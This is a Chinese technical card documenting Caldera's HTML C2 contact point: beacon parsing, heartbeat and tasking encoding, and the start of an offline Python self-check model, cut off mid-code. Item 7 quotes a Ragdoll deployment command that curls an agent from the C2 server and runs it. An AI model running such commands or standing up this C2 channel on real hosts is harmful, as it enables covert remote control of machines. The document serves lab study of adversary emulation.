# Caldera contact_html 接触点（R-C2X-87）

语言/运行时：Python 3.10+（自检单元仅标准库；上游 Caldera 服务端要求 Python 3.11+，见库内 README 第 57–64 行与 `conf/default.yml` 第 55–59 行） ｜ 平台与架构：Linux/Windows（上游 README 第 59–64 行写 Linux 或 macOS；HTML 接触点只依赖 aiohttp/Jinja2，自检单元跨平台） ｜ 依赖与版本：Caldera 固定提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`（Apache-2.0，取得 2026-12-20）的 `Caldera/app/contacts/contact_html.py`（32 行）；`aiohttp==3.14.4`、`aiohttp-jinja2==1.5.1`、`jinja2==3.1.6`（`Caldera/requirements.txt` 第 1、2、7 行） ｜ 前提与权限：仅本地隔离靶场或回环；服务端已配置 `app.contact.html`（默认 `/weather`）并可加载 `weather.html` 模板；`contact_html.py` 不校验令牌、无 TLS，须限制来源与监听地址 ｜ 动作：`Contact.start` 以 `*` 把 `app.contact.html` 注册到 router → `@template('weather.html')` 的 `_accept_beacon` 读 `await request.text()`、`decode_bytes` 解 Base64 JSON profile、置 `paw` 与 `contact='html'` → `contact_svc.handle_heartbeat(**profile)` → 返回 `paw`、`await agent.calculate_sleep()`、`watchdog` 与双层 JSON 编码 `instructions`，整体 Base64 放入模板变量 `instructions` 渲染页面；异常分支返回 `instructions=[]`；并说明 Stockpile `Ragdoll` ability 的页面轮询形态 ｜ 占位符：`<C2_HOST>`、`<HTML_CONTACT_PATH>`、`<WEATHER_TEMPLATE>`、`<AGENT_PAW>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-87，用于离线读懂 Apache Caldera 固定提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b` 的 HTML 接触点 `Caldera/app/contacts/contact_html.py`（32 行）。它和 [HTTP接触点服务.md](HTTP接触点服务.md)（R-C2X-05）共用 `contact_svc.handle_heartbeat`，但入口不是 `POST /beacon` 返回 Base64 文本，而是把 `POST/GET/...` 通配路由到 `app.contact.html`（默认 `/weather`），用 `aiohttp_jinja2` 的 `weather.html` 模板渲染页面，把 Base64 的响应 JSON 放进模板变量 `instructions`。上游原文按原相对路径保存在库内 [Caldera/](../../Caldera/README.md)，核心文件为 [contact_html.py](../../Caldera/app/contacts/contact_html.py)、共用心跳 [contact_svc.py](../../Caldera/app/service/contact_svc.py)、[c_agent.py](../../Caldera/app/objects/c_agent.py)，配置 [default.yml](../../Caldera/conf/default.yml) 第 14 行 `app.contact.html: /weather`，配套 capability 为 [Ragdoll YAML](../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml)；逐文件哈希见 [校验清单.sha256](../../校验清单.sha256)，发布者、许可与范围见 [来源说明](../../../../参考资料/来源说明/红队与对抗/控制通道与远程任务.md)，接触点总表见 [部署与contact对照.md](部署与contact对照.md)（R-C2X-D06）。

**库内缺口**：固定提交快照没有 `templates/` 与 `weather.html` 正文，也没有 `server.py` 里配置 `aiohttp_jinja2` 加载器的代码；`BaseWorld.decode_bytes`/`encode_string` 与 `jitter()` 的实现也不在库内。`contact_html.py` 的模板名硬编码为 `'weather.html'`（第 19 行），本卡用占位符 `<WEATHER_TEMPLATE>` 表示模板名并在自检模型里使用**自写的样例模板**，不声称是上游模板。关于 `Ragdoll` 的 HTTP 方法、请求体格式与 `-W` 语义，库内只有 ability YAML 的调用命令，`ragdoll.py` 正文未归档，相关描述均标为推断或未核对。

本卡附带单文件 `html_contact_check.py`：只用 Python 3.10+ 标准库，在内存中模拟 `Application.router.add_route('*', ...)`、`template` 装饰器渲染、`Request.text()`、`Base64(JSON)` 双向编解码、`handle_heartbeat` 注册/结果/指令分支与 `weather.html` 样例页面；**不导入 aiohttp、不打开套接字、不监听端口、不发起请求、不启动 Caldera**。配置注入、JSON Lines 日志、退出码与短码按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。安全边界：全部示例只使用 `127.0.0.1`、占位符路径、测试 paw 与样例 HTML，不写真实 C2 地址、公网 IP、真实域名、令牌、凭据与密钥；实际部署验证只在已授权隔离靶场并按收尾步骤清理。

证据状态：**文档核对**。上游行为来自库内固定提交源码与官方文档核对；自检脚本仅做离线内存模型验证（在本地运行也只覆盖模型逻辑，不等于 `contact_html.py` 服务端实测），未启动 Caldera、未生成模板页面实测、未采集 Web 访问日志。

### 调用链关键约定与易错点

1. **路由与生命周期**。`Contact.__init__`（`contact_html.py` 第 10–14 行）只设置 `name='html'`、`description='Accept beacons through an HTML page'`、`app_svc`、`contact_svc`，**没有创建 `self.log`，也没有 `stop()`**。`start()`（第 16–17 行）执行 `self.get_config('app.contact.html')` 并调用 `self.app_svc.application.router.add_route('*', <路径>, self._accept_beacon)`：方法 `'*'` 让任意 HTTP 方法进入同一 handler；路径从 `conf/default.yml` 第 14 行读取，默认 `/weather`。`ContactService._start_c2_channel` 用 `loop.create_task(contact.start())` 启动（`contact_svc.py` 第 161–164 行），`_stop_c2_channel` 仅在 `hasattr(contact, 'stop')` 时调用（第 171–173 行），故 HTML 接触点没有独立停止动作，路由随进程退出消失；已部署 agent 也收不到停止通知。上游 README 第 57–64 行面向 Linux 或 macOS；`aiohttp`/Jinja2 本身跨平台，本卡按需求行列 Linux/Windows 服务端。

2. **`@template('weather.html')` 与响应形态**。`_accept_beacon` 被 `aiohttp_jinja2.template('weather.html')` 装饰（第 19 行）：handler 返回模板上下文 dict，装饰器渲染为 HTML 响应，而不是 `contact_http.py` 那样 `return web.Response(text=Base64)`。正常分支返回 `dict(instructions=self.encode_string(json.dumps(response)))`（第 30 行），页面变量 `instructions` 是 **Base64 文本**；异常分支返回 `dict(instructions=[])`（第 31–32 行），变量是 **Python 列表**，在模板中通常渲染为 `[]` 或空内容（取决于模板写法）。库内没有 `weather.html`、`server.py` 与 Jinja2 loader 配置，模板正文、变量位置、是否自动转义、HTML 结构均需在实际部署时核对；本卡自检模板只用 `<div id="instructions">{{ instructions }}</div>` 演示页面内嵌形态。

3. **请求体：任意方法、只读正文、Base64 JSON profile**。第 22 行 `profile = json.loads(self.decode_bytes(await request.text()))` 只读取请求体文本（不读查询串），先解 Base64，再按 UTF-8 解码去掉 CR/LF，最后 `json.loads`。客户端必须把整个 profile JSON 对象 Base64 后放进请求体；裸 JSON、空体、顶层非对象都会后续失败。`BaseWorld.decode_bytes` 未归档，本卡模型按 HTTP 卡对源码调用方式的核对记录实现：`b64decode`（`validate=False`，忽略空白等非字母字符）→ UTF-8 宽松解码 → 去 CR/LF；因此有些“无效 Base64”不会在解码行报错，而会在 JSON 解析或 `profile.get`/`profile['paw']` 处抛异常。因为路由为 `'*'`，GET/POST/PUT 等方法都会进入 handler；GET 无正文时 `json.loads('')` 失败，仍返回 200 的模板页面（空指令）。

4. **`paw`、`contact` 与 `handle_heartbeat(**profile)`**。第 23 行 `profile['paw'] = profile.get('paw')` 把缺失 `paw` 置为 `None`，顶层不是 dict（数组、字符串、数字、`null`）时在此抛异常；第 24 行 `profile['contact'] = 'html'` **无条件覆盖**请求自带 `contact`（对比 `contact_http.py` 用 `profile.get('contact', self.name)`）。第 25 行把 profile 全部字段作为关键字参数传给 `contact_svc.handle_heartbeat(**profile)`：先 `results = kwargs.pop('results', [])`，旧 `paw` 经 `_sanitize_paw` 只保留 `\w`、`.`、`-`（`contact_svc.py` 第 106–112 行），按 `paw` 查找已有 agent；找到则 `heartbeat_modification(**kwargs)` 刷新动态字段并逐条保存 results，找不到则用 `agents.yml` 的 `sleep_min: 30`、`sleep_max: 60`、`watchdog: 0`（第 5–8 行）构造新 agent（`contact_svc.py` 第 78–83 行），`Agent.__init__` 在 `paw` 为空时生成 6 位小写字母（`c_agent.py` 第 121 行）。易错点：新 agent profile 若自带 `sleep_min`/`sleep_max`/`watchdog` 之一，`dict(sleep_min=..., sleep_max=..., watchdog=..., **kwargs)` 因重名关键字抛 `TypeError` 进入空指令分支；`paw` 含非法字符会被清洗成另一个标识，客户端不采用响应 `paw` 就会每次像新 agent；results 每项缺 `id`、`output`、`pid`、`status` 会在循环中抛 `KeyError`/`TypeError`（`Result(**result)` 第 69 行、`result['pid']` 第 73 行），被 HTML handler 吞掉返回空指令，且可能已经执行部分保存。

5. **响应字段与双层 `instructions`**。第 26–29 行构造 `dict(paw=agent.paw, sleep=await agent.calculate_sleep(), watchdog=agent.watchdog, instructions=json.dumps([json.dumps(i.display) for i in instructions]))`；`calculate_sleep()`（`c_agent.py` 第 175–176 行）把 `sleep_min/sleep_max` 拼成 `'30/60'` 交给未归档的 `BaseWorld.jitter()`，在 30–60 秒间随机取整数秒，不是 D02 的 `interval×(1±jitter/100)`；`watchdog=0` 按官方文档表示失联不自动终止。`instructions` 经过**两层** `json.dumps`：外层是 JSON 数组字符串，每个元素是单条 `i.display` 的 JSON 字符串；整个响应再 `json.dumps` 后整体 Base64 放入模板变量。客户端解析顺序：抓取页面 → 取 `instructions` 变量文本 → Base64 解码 → 解析响应 JSON → 读取字符串 `instructions` → `json.loads` 两次得到指令对象。`i.display` 的源码不在库内快照，`contact_svc.py` 第 190–198 行实参给出核心字段 `id`、`sleep`（该指令执行后的暂停秒数，来自 `link.jitter`，operation 默认 `2/8` 随机整数）、`command`、`executor`、`timeout`、`payloads`、`uploads`、`deadman`、`delete_payload`。带 `results` 的心跳由 `handle_heartbeat` 返回空列表（第 75–76 行），响应里的 `instructions` 为字符串 `"[]"`。

6. **异常分支静默、HTTP 仍是页面**。第 31–32 行 `except Exception: return dict(instructions=[])` 捕获该 handler 内的全部异常；文件内没有日志调用（`Contact` 未创建 logger），不会像 `contact_http.py` 第 37–38 行那样记录 `Malformed beacon: ...`。只要模板能渲染，异常分支仍返回 200 的 HTML，只是页面中的 `instructions` 不是可解码的 Base64 JSON；若模板缺失/渲染报错，异常发生在装饰器层，才可能表现为 500。因此仅凭 Web 访问日志状态码不能区分正常心跳与解析失败，需要结合响应体特征、服务端 agent/结果存储变化与主机进程行为判断。

7. **与 Stockpile `Ragdoll` 的页面轮询形态**。`Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml` 定义 `name: Ragdoll`、`description: A Python agent which communicates via the HTML contact`、`tactic: command-and-control`、`technique.attack_id: T1071.001`，只有 `darwin`/`linux` 两个 `sh` 块：`server="#{app.contact.http}"` → `curl -s -X POST -H "file:ragdoll.py" -H "platform:darwin|linux" $server/file/download > ragdoll.py` → `pip install requests beautifulsoup4` → `python ragdoll.py -W $server#{app.contact.html}`；cleanup 仅 `pkill -f ragdoll`，不删除 `ragdoll.py`。`app.contact.http` 在 `conf/default.yml` 第 15 行为 `http://0.0.0.0:8888`，`port: 8888` 在第 45 行，故靶场示例页面 URL 形态为 `http://<C2_HOST>:8888<HTML_CONTACT_PATH>`（本卡不建网络连接）。`requests`+`beautifulsoup4` 与“抓取 HTML 页面并解析嵌入变量”一致，但 `ragdoll.py` 正文未归档，轮询方法、请求头/UA、是否把 profile 放进 POST 正文、`-W` 含义、sleep 使用方式**写卡时未核对**，不可当作源码事实。`agents.yml` 第 9–12 行把 Ragdoll 能力列入 deployments。

8. **与自研 D03/D04 不混用**。HTML 接触点没有 D03 的 4 字节长度前缀与 `v/type/sid/tid/seq/total/enc/ts/data` 信封，也没有 D04 的 `/register`、`/poll`、`/result` 或 `rc/err` 错误信封；它只是“Base64 JSON profile → 模板页面内 Base64 JSON 响应”。`contact_html.py` 不校验任何令牌、未配置 TLS（HTTPS 需外部反向代理或插件）；本卡自检只使用 D02 的四层配置、JSON Lines 日志与退出码，不把 D02 令牌或 D03 帧套到该页面接口上。

## 配置、占位符与日志

只列本卡用到的占位符：D02 已有 `<C2_HOST>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内声明的 `<HTML_CONTACT_PATH>`、`<WEATHER_TEMPLATE>`、`<AGENT_PAW>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。卡内不设 `<C2_PORT>` 等未用占位符；上游服务端口 `8888` 只在说明中出现，自检不建立网络连接。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<C2_HOST>`（D02 2.2） | host，默认 `127.0.0.1`；仅回环/私网 IP 或 `.test`/`localhost` 本地域名，不含 scheme、端口、路径 | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `--c2-host` | Caldera 服务主机；自检只用于配置校验与摘要输出，不发起连接 |
| `<HTML_CONTACT_PATH>`（本卡新增） | string，默认 `/weather`；以 `/` 开头，仅 `[A-Za-z0-9._~/-]`，长度 1–256，不含 `?`/`#`/`//` | `html_contact_path` | `CSKF_HTML_CONTACT_PATH` | `CSKF_HTML_CONTACT_PATH_DEFAULT` | `--html-contact-path` | 映射 Caldera 配置键 `app.contact.html`（`conf/default.yml` 第 14 行默认 `/weather`），以 `*` 注册到 router |
| `<WEATHER_TEMPLATE>`（本卡新增） | string，默认 `weather.html`；相对模板名，以 `.html` 结尾，长度 ≤255，不含 `..`、`//`，不以 `/` 开头 | `weather_template` | `CSKF_WEATHER_TEMPLATE` | `CSKF_WEATHER_TEMPLATE_DEFAULT` | `--weather-template` | 对应第 19 行 `@template('weather.html')`；上游模板文件未归档，自检用样例模板并以该名绑定 |
| `<AGENT_PAW>`（本卡新增） | string，默认 `labpaw01`；`^[A-Za-z0-9_.-]{1,64}$` | `agent_paw` | `CSKF_AGENT_PAW` | `CSKF_AGENT_PAW_DEFAULT` | `--agent-paw` | 自检测试 agent 标识；字符集与 `_sanitize_paw` 保留集合一致；真实新 agent 由服务端生成 6 位小写字母 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与 `NaN/Infinity`；未知字段只记 WARN 字段名 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自检程序自有选项：`--selftest`（默认模式，离线内存自检）、`--help`。合并顺序为命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 默认值。错误分类：未知/缺值参数、格式不符、`log_level` 非枚举、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件或超 1 MiB 退出 3（`E_JSON`）；JSON 字段类型不是字符串退出 3（`E_VERIFY`）；配置读取权限被拒退出 4（`E_PERM`）；其他读取/未预期异常退出 2（`E_INTERNAL`）。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "c2_host": "127.0.0.1",
  "html_contact_path": "/weather",
  "weather_template": "weather.html",
  "agent_paw": "labpaw01",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；上游 `app.contact.html` 默认 `/weather`，若在 Caldera 配置里改路径需同步本文件；默认配置不存在时跳过 JSON 层并记 WARN。JSON 块按 RFC 8259 不支持注释与尾随逗号。
检测/噪声：读取配置不产生网络包、监听端口或模板渲染；`config.loaded` 只记主机、路径、模板名、paw、日志级别与是否加载了 JSON，不打印配置文件原文；未知字段只记字段名。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `htmlcheck`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`remote_addr`、`bytes`、`duration_ms`（本程序当前把 `bytes` 用于预留摘要时省略，不伪造流量字节）。事件名：`config.loaded`、`config.unknown_field`（WARN）、`config.default_missing`（WARN）、`route.registered`（DEBUG）、`contact.start`、`heartbeat.new_agent`（DEBUG）、`selftest.begin`、`selfcheck.ok`、`fatal`。这些是**自检程序自产日志**，不是 Caldera 服务端日志，也不等同于真实 Web 访问日志。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"htmlcheck","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=127.0.0.1 path=/weather template=weather.html paw=labpaw01 log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.130Z","level":"DEBUG","component":"htmlcheck","event":"route.registered","session_id":"","task_id":"","rc":0,"msg":"route registered: method=* path=/weather"}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"htmlcheck","event":"contact.start","session_id":"","task_id":"","rc":0,"msg":"html contact route registered: path=/weather method=*"}
{"ts":"2026-12-23T08:00:00.140Z","level":"DEBUG","component":"htmlcheck","event":"heartbeat.new_agent","session_id":"","task_id":"","rc":0,"msg":"new html agent created: paw=labpaw01"}
{"ts":"2026-12-23T08:00:00.900Z","level":"INFO","component":"htmlcheck","event":"selfcheck.ok","session_id":"","task_id":"","rc":0,"msg":"offline contact_html self-check passed (no network, no Caldera)"}
```

条件：仅在已授权隔离靶场运行自检时查看；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`--log-level DEBUG` 才会出现 `route.registered` 与 `heartbeat.new_agent`。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 不含 profile 原文、Base64 报文、paw 之外的身份信息与任何密钥；paw 为测试占位值。

| 退出码 | 短码 | 触发场景（本卡自检程序实际返回；上游常驻服务端异常在 handler 内吞掉，不会因此退出） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部离线场景通过并输出 `self-check ok` |
| 1 | `E_ARG` | 未知参数、缺值或空值；`c2_host` 非回环/私网或非 `.test` 本地名；`html_contact_path`/`weather_template`/`agent_paw` 格式不符；`log_level` 非枚举；显式 `--config`/`CSKF_CONFIG` 路径不存在或读到目录；模型注册路由路径非法 |
| 2 | `E_INTERNAL` | `main` 兜底未预期异常；配置读取的非常见 I/O 失败；自检不联网、不打开 socket，因此不产生 `E_NET`/`E_TIMEOUT` |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件、超 1 MiB（`E_JSON`）；JSON 字段类型非字符串、模板渲染缺少变量、模型页面解析/断言失败（`E_VERIFY`）；handler 内的 Base64/JSON 校验失败被 `except Exception` 捕获并转为空 `instructions`，不向上抛出 |
| 4 | `E_PERM` | 配置文件存在但读取权限被拒（`E_PERM`）；本卡未使用 `E_AUTH` |

构建：无编译步骤（Python 3.10+ 仅标准库；保存为 `html_contact_check.py` 后可用 `python3 -m py_compile html_contact_check.py` 做语法检查，不产生需提交的二进制产物，`__pycache__` 用后删除）；上游运行要求 `aiohttp==3.14.4`、`aiohttp-jinja2==1.5.1`、`jinja2==3.1.6`（`Caldera/requirements.txt` 第 1、2、7 行）。

校验：`python3 html_contact_check.py --selftest`（离线内存模型，不联网、不打开监听；期望 `stdout` 最后一行 `self-check ok`、退出码 0，前面输出校准摘要；非法参数/配置退出 1、3 或 4；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；本卡未启动 Caldera 实测）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `# html_contact_check.py 第 n/11 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `html_contact_check.py`。第 1–3 段为 D02 配置/日志、编解码与模板/路由模型，第 4–5 段为心跳与 `Contact` 主链，第 6–7 段为配置加载与校验，第 8–11 段为离线自检场景与入口。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向；模型与上游的差异均在注释和解析中标注。

### 1. 文件头、常量、受控错误与 JSON Lines 日志

本段给出 `html_contact_check.py` 的用途、标准库导入、D02 退出码、日志级别阈值、配置与请求上限、隔离默认值、格式正则、`CheckError` 类和 `emit_log`。`emit_log` 输出固定字段 JSON Lines 到 `stderr`，低于当前阈值直接丢弃，`msg`/`err` 截断到 256 字符，写失败不影响程序退出码；日志中不打印配置原文与报文内容。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# html_contact_check.py 第 1/11 段：文件头、常量、错误类型与 JSON Lines 日志
"""Caldera contact_html 离线对照与自检单元（仅标准库，不联网、不启动 Caldera）。

对照库内 Apache Caldera 固定提交 c6de8f6ae31e4913e7fe7903cf04e6923bb0296b 的
app/contacts/contact_html.py（32 行）：
  - Contact.start 读取 app.contact.html，并以 '*' 注册到 aiohttp router；
  - @template('weather.html') 的 _accept_beacon 读取 Base64 JSON profile，
    置 paw 与 contact='html' 后调用 contact_svc.handle_heartbeat(**profile)；
  - 响应含 paw/sleep/watchdog/instructions，整体 Base64 后写入模板变量 instructions；
  - 任意异常返回 dict(instructions=[])，由模板渲染为空指令页面。
本文件模拟 route、模板渲染与心跳，不含 aiohttp 依赖；配置注入、JSON Lines 日志与
退出码按 R-C2X-D02 公共约定执行。示例地址只使用回环或隔离靶场占位值。
"""
from __future__ import annotations

import asyncio
import base64
import binascii
import datetime
import functools
import html
import ipaddress
import json
import os
import random
import re
import sys
from dataclasses import dataclass, field
from typing import Any, Awaitable, Callable

# D02 第 5.1 节进程退出码：0 成功、1 参数错误、2 内部错误、3 校验失败、4 权限不足。
EXIT_OK = 0
EXIT_ARG = 1
EXIT_INTERNAL = 2
EXIT_VERIFY = 3
EXIT_PERM = 4

# D02 第 4.1 节日志级别与阈值；低于阈值的日志不写 stderr。
LOG_LEVELS = {"DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3}
_LOG_STATE = {"threshold": 1, "level_name": "INFO"}

# 配置、请求上限与隔离靶场默认值；DEFAULT_* 模拟 D02 的编译期默认宏。
MAX_CONFIG_BYTES = 1048576
MAX_REQUEST_TEXT_BYTES = 1048576
DEFAULT_CONFIG_PATH = "./cskf.json"
DEFAULT_C2_HOST = "127.0.0.1"
DEFAULT_HTML_CONTACT_PATH = "/weather"
DEFAULT_WEATHER_TEMPLATE = "weather.html"
DEFAULT_AGENT_PAW = "labpaw01"
DEFAULT_LOG_LEVEL = "INFO"

# 字段格式：路径取自 aiohttp 路由形状，模板名对齐上游第 19 行 @template('weather.html')。
HOST_RE = re.compile(r"^[A-Za-z0-9.-]{1,253}$")
CONTACT_PATH_RE = re.compile(r"^/[A-Za-z0-9._~/-]{0,255}$")
TEMPLATE_RE = re.compile(r"^[A-Za-z0-9._/-]{1,248}\.html$")
PAW_RE = re.compile(r"^[A-Za-z0-9_.-]{1,64}$")
INSTRUCTIONS_BLOCK_RE = re.compile(r'<div\s+id="instructions">(.*?)</div>', re.DOTALL)
KNOWN_CONFIG_FIELDS = {
    "c2_host", "html_contact_path", "weather_template", "agent_paw", "log_level",
}

class CheckError(Exception):
    """受控错误：携带 D02 退出码、E_* 短码与简短原因，供 main 统一输出 fatal。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(detail)
        self.code = code
        self.short = short
        self.detail = detail

def _json_escape(value: str) -> str:
    """把单行文本转成 JSON 字符串内容，不转义非 ASCII 字符。"""
    return json.dumps(value, ensure_ascii=False)[1:-1]

def emit_log(level: str, event: str, rc: int, msg: str, *,
             err: str | None = None, remote_addr: str | None = None,
             bytes_count: int | None = None,
             duration_ms: int | None = None) -> None:
    """按 D02 第 4 节向 stderr 写一条 JSON Lines；低于阈值或写失败不改退出码。

    固定字段每行必出；可选字段仅在提供时输出，不写 null 占位。
    """
    if LOG_LEVELS.get(level, 3) < _LOG_STATE["threshold"]:
        # 低于当前日志阈值的消息丢弃，避免 DEBUG 细节淹没关键失败记录
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    # RFC 3339 UTC 毫秒时间戳，固定带 Z 后缀，不使用本地时区
    ts = now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"
    line = (
        '{"ts":"' + ts + '","level":"' + level + '","component":"htmlcheck",'
        '"event":"' + _json_escape(event) + '","session_id":"","task_id":"",'
        '"rc":' + str(rc) + ',"msg":"' + _json_escape(msg[:256]) + '"'
    )
    # 可选字段按需追加，err 同样限长 256 字符
    if err is not None:
        line += ',"err":"' + _json_escape(err[:256]) + '"'
    if remote_addr is not None:
        line += ',"remote_addr":"' + _json_escape(remote_addr[:64]) + '"'
    if bytes_count is not None:
        line += ',"bytes":' + str(int(bytes_count))
    if duration_ms is not None:
        line += ',"duration_ms":' + str(int(duration_ms))
    # 写 stderr；重定向/管道失败不影响调用方流程与退出码
    try:
        sys.stderr.write(line + "}\n")
        sys.stderr.flush()
    except Exception:
        pass
```

条件：见卡头前提；本段另需 Python 3.10+ 标准库与可写 `stderr`（不支持时写失败被忽略）；所有默认值仅用于隔离靶场。
检测/噪声：本段只有声明与日志写出，无实际内存传播；`emit_log` 产生 `stderr` JSON Lines（程序自产记录，非系统遥测），不写配置原文、请求体或模板页面。

### 2. Base64 编解码、双层 instructions 与 weather 模板模型

本段实现 `contact_html.py` 第 22、29、30 行依赖的编码规则：`encode_string`/`decode_bytes` 模型化未归档的 `BaseWorld` Base64 文本方法，`encode_instructions_field`/`decode_instructions_field` 复现并反向解析两层 JSON 编码；`SAMPLE_WEATHER_TEMPLATE` 与 `render_weather_template`/`extract_page_instructions`/`decode_page_payload` 模拟 `aiohttp_jinja2` 渲染与页面抓取。样例模板是自写替身，非上游 `weather.html`。

```python
# html_contact_check.py 第 2/11 段：Base64 编解码、双层 instructions 与天气模板模型
def encode_string(text: str) -> str:
    """模型化 BaseWorld.encode_string：UTF-8 编码文本后整段 Base64，返回 ASCII 文本。"""
    return base64.b64encode(text.encode("utf-8")).decode("ascii")

def decode_bytes(text: str) -> str:
    """模型化 BaseWorld.decode_bytes：Base64 文本 -> 字节 -> UTF-8 文本并去掉 CR/LF。

    上游 BaseWorld 未归档，本实现按 contact_html.py 第 22 行调用方式与 HTTP 卡的
    核对记录建模：b64decode（validate=False 忽略空白/非字母字符）后 UTF-8 宽松解码；
    非 ASCII 文本或 Base64 语法错误按 E_VERIFY 拒绝。
    """
    if not isinstance(text, str):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "base64 输入必须是文本")
    try:
        raw_text = text.encode("ascii")
    except UnicodeEncodeError as exc:
        # 请求体含非 ASCII 字符：Base64 文本应为 ASCII，直接归校验失败
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "base64 文本含非 ASCII 字符") from exc
    try:
        # validate=False 与上游 b64decode 对齐：忽略空白/无效字符，交给 json.loads 把关
        decoded = base64.b64decode(raw_text)
    except (binascii.Error, ValueError) as exc:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"非法 base64：{exc}") from exc
    # 上游调用语义：UTF-8 宽松解码并去掉 CR/LF，返回待 json.loads 的文本
    return decoded.decode("utf-8", errors="ignore").replace("\r", "").replace("\n", "")

def encode_profile_text(profile: dict[str, Any]) -> str:
    """把 agent profile 序列化为 JSON 文本，再整体 Base64 作为请求体文本。"""
    return encode_string(json.dumps(profile))

def encode_instructions_field(instructions: list[Any]) -> str:
    """复现第 29 行：json.dumps([json.dumps(i.display) for i in instructions])。

    返回值是字符串：外层 JSON 数组，每个元素是一条指令 display 的 JSON 字符串。
    """
    # 每条指令先单独序列化 i.display；外层再把字符串数组整体序列化
    encoded_items = [json.dumps(item.display) for item in instructions]
    return json.dumps(encoded_items)

def decode_instructions_field(field_value: Any) -> list[dict[str, Any]]:
    """反向解析 response['instructions'] 的两层 JSON 编码，返回指令对象列表。"""
    outer = json.loads(field_value)
    if not isinstance(outer, list):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "instructions 第一层不是数组")
    result: list[dict[str, Any]] = []
    for entry in outer:
        # 每个数组项必须是 JSON 字符串，再解析第二层得到 display 对象
        if not isinstance(entry, str):
            raise CheckError(EXIT_VERIFY, "E_VERIFY", "instructions 数组项不是字符串")
        inner = json.loads(entry)
        if not isinstance(inner, dict):
            raise CheckError(EXIT_VERIFY, "E_VERIFY", "instructions 第二层不是对象")
        result.append(inner)
    return result

# 自检样例模板：上游 weather.html 未归档，模板结构与变量位置未知。
# 这里只放 contact_html.py 第 30 行传入的唯一变量 instructions，
# 以 <div id="instructions"> 包裹，演示“页面正文嵌 Base64 文本”的观测形态。
SAMPLE_WEATHER_TEMPLATE = """<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Weather</title></head>
<body>
<h1>Lab Weather</h1>
<div id="instructions">{{ instructions }}</div>
</body>
</html>
"""

def render_weather_template(template_name: str, context: dict[str, Any]) -> str:
    """模型化 aiohttp_jinja2 渲染：替换 {{ instructions }}，其余 HTML 原样返回。

    正常分支 instructions 是 Base64 字符串；异常分支是 Python 列表 []，
    str([]) 渲染为 "[]"，与 Base64 文本明显不同（真实模板写法可能不同）。
    """
    if "instructions" not in context:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "模板上下文缺少 instructions")
    if not TEMPLATE_RE.fullmatch(template_name):
